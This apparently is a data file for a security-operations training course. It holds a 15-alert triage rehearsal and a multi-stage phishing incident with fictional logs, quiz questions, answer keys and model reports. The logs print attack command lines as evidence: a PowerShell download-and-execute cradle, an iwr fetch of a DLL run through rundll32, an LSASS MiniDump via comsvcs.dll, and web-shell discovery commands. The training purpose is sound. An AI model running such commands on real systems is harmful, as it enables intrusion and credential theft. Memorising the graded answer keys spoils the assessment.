/* Course 11 — capstone practice: a 15-alert shift queue and a full multi-stage incident. Rehearsals only: the capstone itself is graded on unseen external material and recorded on the assessment page. Fictional data; documentation address ranges. */
window.SOC = window.SOC || {};
(function (S) {
  S.exams = S.exams || {};
  S.exams.c11 = { kind: "record", practice: ["cap-01", "cap-02"],
    intro: "The capstone is graded across fifty-plus unseen alerts from external platforms (weeks 25–26) and one full incident, against the rubric below. Two rehearsals live here: a 15-alert shift under the capstone thresholds (85% accuracy) and a multi-stage incident. Use them as warm-ups — the curriculum requires unseen material for the real thing." };

  const A = (id, t, ctx, v, s, e, why) => ({ id, t, ctx, v, s, e, why });
  S.labs.push({ id: "cap-01", area: "triage", kind: "queue", after: "c11", title: "Capstone rehearsal: 15-alert shift", mins: 90, passAcc: .85, overMax: 1,
    brief: `<p><b>Shift rehearsal</b> · Thursday 3 Dec 2026, 14:00 UTC. Fifteen alerts, mixed sources. Capstone rules: visible clock, no hints, a verdict for every alert, note the minutes you spend on each in the justification field. Pass here: 85% verdict accuracy, no missed high/critical TP, at most one over-escalation, the right first pick and a usable escalation for C13.</p>
<p><b>Context</b> · Honeytoken accounts (names starting <code>svc_legacy</code>) exist only to be detected. Corporate VPN egress is in Ashburn, US. Intune deploys Google's updater. CHG-2262: j.berg patching CV-APP02 with PsExec today. The marketing agency share is contracted (CHG-2240-M).</p>`,
    alerts: [
      A("C1", "Password spray — Entra ID", ["198.51.100.140 tried 60 users, one attempt each, 13:10–13:22", "0 successes; Conditional Access blocked the IP's country", "No other activity from the IP"], "tp", "medium", false, "Real attack, fully unsuccessful and already blocked: TP, handled at L1 (confirm no success, block IP, note)."),
      A("C2", "Office app spawned PowerShell — CV-FIN-WS05", ["excel.exe → powershell.exe -w hidden -enc …", "Decoded: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.140/p')", "13:41 connection established to 203.0.113.140:80; 13:42 new process rundll32 from %TEMP%"], "tp", "high", true, "Macro-driven download and execution with outbound connection: workstation compromise. Isolate per playbook and escalate."),
      A("C3", "Sign-in from new country — t.ng", ["Sign-in from Spain at 09:12, compliant registered laptop, MFA number-match approved by t.ng", "HR calendar: t.ng on annual leave in Spain 1–5 Dec", "No other anomalies"], "btp", "low", false, "Real new-country sign-in, expected (approved travel, compliant device, user-approved MFA)."),
      A("C4", "New service installed — CV-HR-WS03", ["GoogleUpdaterService, signed by Google LLC", "Installed by the Intune management extension", "Present on 1,900 devices"], "btp", "low", false, "Managed deployment of signed software."),
      A("C5", "Possible DNS tunnelling — CV-ENG-WS03", ["38,000 TXT queries overnight to *.x9f.data-sync.example with 60-character hex labels", "~40 MB of query/response data over DNS", "Domain registered 5 days ago"], "tp", "high", true, "High-entropy labels, TXT volume and a fresh domain: data moving over DNS. Escalate."),
      A("C6", "PUA detected — CV-SAL-LT02", ["“FreePDF Convert Pro” installer flagged as bundled adware", "Quarantined on write; no execution", "User downloaded it from a search ad"], "tp", "low", false, "Unwanted software, contained with no execution: close at L1, inform user, block the source."),
      A("C7", "Account lockout — svc_backup", ["svc_backup locked on CV-FS01, failures from 10.20.1.15 every 30 min", "Known stale saved credential on the backup server (ticket open)", "No other sources"], "btp", "low", false, "Real lockout with a known operational cause; link the ticket and chase the fix."),
      A("C8", "Security log cleared — CV-WEB03", ["Event 1102 at 03:12 on CV-WEB03", "Cleared by adm_svc2, a domain account created yesterday 23:55 with no ticket", "IT on-call does not recognise the account"], "tp", "high", true, "Anti-forensics by an unknown, newly created privileged account: escalate."),
      A("C9", "Large upload — CV-MKT-WS02", ["1.2 GB to the marketing agency's share over HTTPS", "Contracted agency; transfer under CHG-2240-M (campaign video)", "Same destination used weekly"], "btp", "low", false, "Expected transfer to a contracted partner under a change."),
      A("C10", "Honeytoken account used — svc_legacy_admin", ["Kerberos pre-auth failure then TGT request for svc_legacy_admin from 10.20.6.40 (CV-LAB-PC07)", "Account is a decoy with no legitimate use", "10.20.6.40 is a shared lab PC"], "tp", "high", true, "Any use of a honeytoken is malicious by design: someone is enumerating or trying stolen credentials. Escalate."),
      A("C11", "Impossible travel — k.osei", ["London at 08:01 (office IP), Ashburn US at 08:20", "The Ashburn IP is the corporate VPN egress", "Same device, same session token family"], "fp", "low", false, "No travel happened: the rule treats the corporate VPN egress as a location. FP; suggest excluding VPN egress ranges."),
      A("C12", "Malicious URL clicked — d.chen", ["Proxy category “Uncategorised” for events.harborbenefits.example", "Domain registered 2013 (vendor's), urlscan: vendor's event page, no forms", "Linked from the vendor's newsletter with aligned DKIM"], "fp", "low", false, "The click was to the vendor's genuine page; the alert logic equated “uncategorised” with malicious."),
      A("C13", "Web shell — CV-WEB01", ["13:52 file help.aspx written to D:\\inetpub\\uploads\\ by w3wp.exe", "13:54 w3wp.exe → cmd.exe /c whoami; 13:55 w3wp.exe → cmd.exe /c net group \"Domain Admins\" /domain", "Internet-facing server; source of the requests 203.0.113.12"], "tp", "critical", true, "Active web shell on an internet-facing server with domain discovery in progress. Take first; escalate."),
      A("C14", "VPN brute force — admin", ["300 failures for username “admin” from 192.0.2.77, 12:00–12:30", "No such account exists; the IP is now auto-blocked", "No successes from the IP on any service"], "tp", "low", false, "A real but futile attack against a non-existent account, already blocked: close at L1 with a note."),
      A("C15", "PsExec usage — CV-ADM-WS01 → CV-APP02", ["j.berg ran PsExec64 to CV-APP02 at 13:05", "CHG-2262: patching CV-APP02 via PsExec today, owner j.berg", "Commands: msiexec /i patch.msi /qn"], "btp", "low", false, "Approved administrative remote execution under a change.")],
    first: { q: "Which alert do you take first?", o: ["C2 — Office macro with live connection", "C13 — active web shell on an internet-facing server", "C5 — DNS tunnelling", "C8 — log cleared by an unknown account"], a: 1, why: "C13 is critical, internet-facing and actively running commands including domain discovery." },
    escWrite: [{ id: "C13", q: "Write the escalation hand-off for C13.",
      checks: [["critical", "states critical"], ["cv-web01", "names the host"], ["help\\.aspx", "names the web shell"], ["w3wp", "names the IIS worker process"], ["203\\.0\\.113\\.12", "names the source IP"], ["13:5\\d", "gives times"], ["domain admins|net group|discovery", "states the discovery"], ["unknown|not (yet )?known|suspect", "separates known/unknown"], ["isolat|server|decision|tier 2", "states containment decision needed"]],
      model: "<pre class=\"log\">ESCALATION — Active web shell on CV-WEB01 (internet-facing) — CRITICAL — 2026-12-03 14:05 UTC\nWhat: 13:52 w3wp.exe wrote D:\\inetpub\\uploads\\help.aspx; 13:54–13:55 w3wp.exe → cmd.exe whoami and net group \"Domain Admins\" /domain. Requests from 203.0.113.12.\nKnown: attacker can run commands as the app-pool identity and is enumerating domain admins.  Suspected: upload vulnerability in the web app.\nUnknown: credentials obtained, other web shells, lateral movement.\nDone: none on the server (server isolation is a business decision) — request immediate block of 203.0.113.12 at the WAF and Tier 2 containment of CV-WEB01; package collection requested.\nIOCs: help.aspx (hash pending), 203.0.113.12.</pre>" }],
    model: `<p><b>Order:</b> C13 → C2 → C8 → C10 → C5, then the closes. <b>Escalate (5):</b> C13 critical, C2, C5, C8, C10 high. <b>Close as TP at L1 (3):</b> C1, C6, C14 — real but contained. <b>BTP (5):</b> C3, C4, C7, C9, C15. <b>FP (2):</b> C11 (VPN egress geo), C12 (vendor's genuine page).</p>`,
    pitfalls: "Escalating every TP (C1, C6 and C14 are contained — escalating them is over-escalation); calling the honeytoken a failed logon; treating VPN egress as travel; missing that C13 is running domain discovery right now." });

  // ---------- full incident rehearsal
  S.labs.push({ id: "cap-02", area: "ir", after: "c11", title: "Capstone rehearsal: the full incident (HR recruitment lure)", mins: 120,
    brief: `<p><b>Situation</b> · Thursday 3 Dec 2026, 11:30 UTC. The proxy blocked two uploads to a file-sharing site, one from a server. You are asked to work the whole incident: from initial access to the attempted exfiltration, with timeline, ATT&amp;CK mapping, IOCs, impact, hand-off and remediation.</p>
<p><b>Assets</b> · <b>CV-HR-WS07</b> (10.20.4.90) n.patel, HR recruiter — local administrator on the workstation (legacy exception) · <b>CV-FS02</b> (10.20.0.52) HR file server, D:\\HR · <b>it.helpdesk2</b> IT helpdesk account, member of “Server Operators” and with admin rights on HR servers · Servers have no direct internet access by policy.</p>`,
    artifacts: [
      { n: "Mail gateway", lines: [
        "2026-12-03 09:12:40  delivered  from: \"Daniel Moss\" <careers@cv-recruit.example>  to: n.patel@cv-corp.example  subject: Application — Senior Payroll Analyst",
        "  attachment: CV_Daniel_Moss.zip (41 KB) → contains CV_Daniel_Moss.pdf.lnk (2 KB)",
        "  auth: spf=pass dkim=pass dmarc=pass (cv-recruit.example, created 2026-11-29)",
        "2026-12-03 09:12:41  delivered same message to 2 other HR mailboxes (not opened per click/EDR data)"] },
      { n: "EDR timeline — CV-HR-WS07", lines: [
        "09:19:55  explorer.exe  ZIP opened → CV_Daniel_Moss.pdf.lnk",
        "09:20:02  explorer.exe → cmd.exe /c start /min powershell -w hidden -c iwr hxxp://198.51.100.61/s.dll -OutFile $env:PUBLIC\\s.dll",
        "09:20:06  powershell.exe network GET 198.51.100.61/s.dll → 200, 288 KB",
        "09:20:09  powershell.exe → rundll32.exe C:\\Users\\Public\\s.dll,Start",
        "09:21:10  rundll32.exe network TLS 192.0.2.150:443 (SNI upd.telemetry-cdn.example) — repeats every ~300 s",
        "09:58:30  rundll32.exe → cmd.exe /c whoami /groups & net localgroup administrators",
        "10:05:12  rundll32.exe → rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\m.dmp full   (PID 624 = lsass.exe)",
        "10:05:14  file written C:\\Users\\Public\\m.dmp (54 MB)",
        "10:09:40  file deleted C:\\Users\\Public\\m.dmp",
        "11:04:31  SMB inbound write C:\\Users\\Public\\hr.7z (212 MB) from 10.20.0.52",
        "11:10:02  rundll32.exe network HTTPS POST store.paste-drop.example/up → blocked by proxy"] },
      { n: "Windows Security — CV-HR-WS07 and CV-FS02", lines: [
        "08:40:11  CV-HR-WS07  4624  it.helpdesk2  LogonType 10 (RDP) from 10.20.2.31 — ticket INC-5501 printer fix",
        "08:58:03  CV-HR-WS07  4634  it.helpdesk2  logoff",
        "10:31:22  CV-FS02     4624  it.helpdesk2  LogonType 3  from 10.20.4.90 (CV-HR-WS07)  NTLM",
        "10:31:40  CV-FS02     4688  it.helpdesk2  cmd.exe /c dir D:\\HR\\Payroll /s",
        "10:36:05  CV-FS02     4688  it.helpdesk2  C:\\ProgramData\\7za.exe a -p**** C:\\ProgramData\\hr.7z D:\\HR\\Payroll\\2026",
        "11:04:29  CV-FS02     4688  it.helpdesk2  cmd.exe /c copy C:\\ProgramData\\hr.7z \\\\10.20.4.90\\C$\\Users\\Public\\",
        "10:44:00  CV-FS02     4624  svc_backup  LogonType 3 from 10.20.1.15 (nightly job overrun — normal per backup team)"] },
      { n: "Proxy and firewall", lines: [
        "10:52:10  10.20.0.52 (CV-FS02)  CONNECT store.paste-drop.example:443  DENIED (policy: servers no direct internet)",
        "10:52:44  10.20.0.52 (CV-FS02)  CONNECT store.paste-drop.example:443  DENIED",
        "11:10:02  10.20.4.90 (CV-HR-WS07)  POST https://store.paste-drop.example/up  DENIED (category: file sharing)",
        "11:10:31  10.20.4.90 (CV-HR-WS07)  POST https://store.paste-drop.example/up  DENIED (category: file sharing)",
        "09:21–11:30  10.20.4.90 → 192.0.2.150:443 ALLOWED, 27 sessions, ~1 KB each",
        "No other large outbound transfers from 10.20.4.90 or 10.20.0.52 (firewall summary 09:00–11:30)"] }],
    qs: [
      { id: "acc", q: "Initial access was:", type: "mcq", o: ["Brute force against VPN", "A recruitment-themed email with a ZIP containing a .pdf.lnk shortcut, opened by n.patel", "A malicious USB", "Exploitation of CV-FS02"], a: 1, why: "Gateway shows delivery at 09:12; EDR shows the LNK opened at 09:19:55." },
      { id: "exec", q: "What ran on CV-HR-WS07?", type: "mcq", o: ["A macro in a Word document", "LNK → cmd → hidden PowerShell download of s.dll → rundll32 s.dll,Start with C2 every ~300 s", "A scheduled task", "Nothing — the email was blocked"], a: 1, why: "09:20:02–09:21:10 chain." },
      { id: "cred", q: "How were credentials obtained?", type: "mcq", o: ["Kerberoasting", "LSASS memory dump with comsvcs.dll MiniDump (possible because n.patel is a local admin)", "Keylogging", "Password spray"], a: 1, why: "10:05:12 MiniDump of PID 624 (lsass)." },
      { id: "acct", q: "Whose credentials were used to move laterally?", type: "text", accept: ["it\\.?helpdesk2"], why: "it.helpdesk2 logged on to CV-HR-WS07 at 08:40 via RDP; its credentials were in LSASS when it was dumped at 10:05, and it appears from CV-HR-WS07 on CV-FS02 at 10:31." },
      { id: "exfil", q: "Did the exfiltration succeed?", type: "mcq", o: ["Yes — 212 MB was uploaded", "No evidence it did: direct attempts from CV-FS02 and from CV-HR-WS07 were denied by the proxy and the firewall shows no other large outbound transfer — but the archive was staged on the workstation, and other channels (e.g. the C2 itself) must be ruled out by Tier 2", "Unknown — no logs", "Yes — over DNS"], a: 1, why: "Attempted, blocked; residual uncertainty stated." },
      { id: "order", q: "Put these in order (1 = first).", type: "order", o: ["Archive of D:\\HR\\Payroll\\2026 created on CV-FS02", "LSASS dumped on CV-HR-WS07", "it.helpdesk2 RDP logon to CV-HR-WS07 for a printer ticket", "LNK opened, s.dll executed, C2 begins", "Archive copied to CV-HR-WS07 and upload attempted (blocked)", "Network logon as it.helpdesk2 from CV-HR-WS07 to CV-FS02"], a: [2, 3, 1, 5, 0, 4], why: "08:40 helpdesk RDP (credentials left in LSASS) → 09:20 execution → 10:05 dump → 10:31 lateral logon → 10:36 archive → 11:04–11:10 staging and blocked upload." },
      { id: "attack", q: "Which ATT&CK techniques are supported by the evidence? (select all)", type: "multi", o: ["T1566.001 Spearphishing Attachment", "T1204.002 User Execution: Malicious File", "T1059.001 PowerShell", "T1218.011 Rundll32", "T1003.001 LSASS Memory", "T1021.002 SMB/Windows Admin Shares", "T1560.001 Archive via Utility", "T1110 Brute Force", "T1486 Data Encrypted for Impact", "T1053.005 Scheduled Task"], a: [0, 1, 2, 3, 4, 5, 6], why: "Brute force, encryption for impact and scheduled tasks have no evidence here." }],
    key: [
      { a: "Mail gateway", m: "careers@cv-recruit", why: "The lure delivery" },
      { a: "EDR timeline — CV-HR-WS07", m: "rundll32\\.exe C:\\\\Users\\\\Public\\\\s\\.dll", why: "Execution of the payload" },
      { a: "EDR timeline — CV-HR-WS07", m: "MiniDump", why: "The LSASS dump" },
      { a: "Windows Security — CV-HR-WS07 and CV-FS02", m: "08:40:11", why: "Why it.helpdesk2's credentials were on the workstation" },
      { a: "Windows Security — CV-HR-WS07 and CV-FS02", m: "10:31:22", why: "The lateral logon" },
      { a: "Proxy and firewall", m: "DENIED", why: "The blocked upload attempts" }],
    verdict: "tp", sev: "critical", esc: true,
    actions: { o: ["Escalate to Tier 2 as a major incident (credential theft of a privileged helpdesk account, payroll data staged)", "Isolate CV-HR-WS07 via EDR (workstation; execution and C2 confirmed)", "Request immediate disable/reset of it.helpdesk2 and reset of n.patel; revoke sessions", "Block cv-recruit.example, 198.51.100.61, 192.0.2.150, upd.telemetry-cdn.example and store.paste-drop.example; purge the email from the two other HR mailboxes", "Isolate CV-FS02 at L1 without consulting anyone", "Close — the exfiltration was blocked", "Disable svc_backup for the 10:44 logon"], req: [0, 1, 2, 3], bad: [4, 5, 6] },
    iocs: { good: ["cv-recruit.example", "198.51.100.61", "192.0.2.150", "upd.telemetry-cdn.example", "store.paste-drop.example", "s.dll", "CV_Daniel_Moss.pdf.lnk", "hr.7z"], bad: ["10.20.0.52", "10.20.4.90", "10.20.1.15", "10.20.2.31"] },
    ents: ["n.patel", "CV-HR-WS07", "it.helpdesk2", "CV-FS02"],
    model: `<p><b>Executive summary.</b> On 3 Dec an HR recruiter opened a fake job application, which installed remote-access malware. The attacker stole an IT helpdesk password from the workstation's memory, used it to reach the HR file server, packed the 2026 payroll folder and tried twice to upload it; both attempts were blocked. Payroll data was staged but there is no evidence it left the network. Critical; escalated.</p>
<p><b>Timeline (UTC).</b> 08:40 it.helpdesk2 RDP to CV-HR-WS07 (INC-5501) — credentials cached · 09:12 lure delivered to n.patel (+2 HR mailboxes, not opened) · 09:19:55 LNK opened · 09:20 PowerShell fetched s.dll from 198.51.100.61; rundll32 ran it; 09:21 C2 to upd.telemetry-cdn[.]example every ~300 s · 09:58 discovery (local admin confirmed) · 10:05 LSASS MiniDump via comsvcs.dll; dump deleted 10:09 · 10:31 it.helpdesk2 network logon CV-HR-WS07 → CV-FS02 · 10:36 7za archive of D:\\HR\\Payroll\\2026 · 10:52 direct upload from CV-FS02 denied · 11:04 archive copied to the workstation · 11:10 upload from CV-HR-WS07 denied.</p>
<p><b>ATT&amp;CK:</b> T1566.001, T1204.002, T1059.001, T1218.011, T1071.001 (web C2), T1003.001, T1078 (valid account), T1021.002, T1560.001, T1567 (attempted).</p>
<p><b>Impact:</b> CV-HR-WS07 compromised; it.helpdesk2 and n.patel credentials exposed (anything cached in LSASS at 10:05); payroll data read and staged. Unknown: data sent through the C2 channel (low volume observed — 27 × ~1 KB — so not the 212 MB archive), other uses of it.helpdesk2.</p>
<p><b>Remediation:</b> immediate — isolate CV-HR-WS07, disable it.helpdesk2, reset n.patel, block IOCs, purge the email; short term — hunt it.helpdesk2 logons estate-wide, delete hr.7z copies, check the other two recipients; long term — remove local admin from HR workstations, stop helpdesk using privileged accounts for interactive desktop support (tiering/LAPS), enable LSASS protection (RunAsPPL/Credential Guard).</p>
<p><b>Not part of it:</b> svc_backup's 10:44 logon from the backup server (known overrun).</p>`,
    pitfalls: "Starting the timeline at the email and missing why it.helpdesk2's credentials were on the workstation; claiming the payroll data was stolen; isolating the file server at L1; listing internal addresses as IOCs; mapping brute force." });
})(window.SOC);
